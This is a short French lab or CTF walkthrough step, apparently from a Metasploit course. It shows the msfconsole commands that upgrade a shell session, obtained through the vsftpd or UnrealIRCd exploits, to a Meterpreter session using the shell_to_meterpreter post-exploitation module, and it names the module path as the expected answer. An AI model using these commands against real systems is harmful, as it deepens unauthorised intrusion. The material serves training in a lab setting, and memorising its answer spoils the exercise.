Depuis une session ouverte sur [vsftpd](#c-ctf-metasploit-vsftpd-234) ou [UnrealIRCd](#c-ctf-metasploit-unrealircd),
faites-la évoluer vers un Meterpreter, bien plus riche qu'un simple shell (autocomplétion, modules de
post-exploitation, moins fragile) :

```
msf6 > background
msf6 > search shell_to_meterpreter
msf6 > use post/multi/manage/shell_to_meterpreter
msf6 post(multi/manage/shell_to_meterpreter) > set SESSION <id de votre session>
msf6 post(multi/manage/shell_to_meterpreter) > run
```

Une nouvelle session apparaît (`sessions -l`), de type `meterpreter`. La réponse attendue ici est le **chemin complet**
du module utilisé.
